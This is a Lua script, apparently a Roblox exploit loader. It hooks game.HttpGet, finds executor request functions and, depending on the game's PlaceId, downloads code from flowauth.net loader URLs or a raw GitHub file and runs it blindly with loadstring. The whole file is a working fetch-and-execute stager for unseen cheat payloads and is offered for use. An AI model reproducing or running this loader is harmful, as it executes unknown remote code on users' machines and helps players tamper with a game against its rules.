local oldGet = game.HttpGet
game.HttpGet = function(self, url, ...)
    local res = oldGet(self, url, ...)
    if type(res) == "table" and res.Body then return res.Body end
    return res
end

local p = game:GetService("Players")
local id = game.PlaceId

local function loadScript(url)
    local req = request or http_request or (syn and syn.request)
    local code = ""
    
    if req then
        local ok, res = pcall(req, {Url = url, Method = "GET"})
        if ok and type(res) == "table" and res.Body then code = res.Body end
    end
    
    if code == "" then
        local ok, res = pcall(game.HttpGet, game, url)
        if ok then code = res end
    end
    
    if code ~= "" then
        local fn = loadstring(code)
        if fn then pcall(fn) end
    end
end

if id == 29437813830973 then
    loadScript("https://flowauth.net/v1/loaders/366f7b277bc500a734165295db2898c6.lua")
elseif id == 72920620366355 then
    loadScript("https://flowauth.net/v1/loaders/420e57cc79bb7dcaa613a7e0b9cba7d1.lua")
elseif id == 97410220632721 then
    loadScript("https://raw.githubusercontent.com/dallasmahnke10-cell/Kraken/main/Dropzone.lua")
else
    print("game not supported")
end
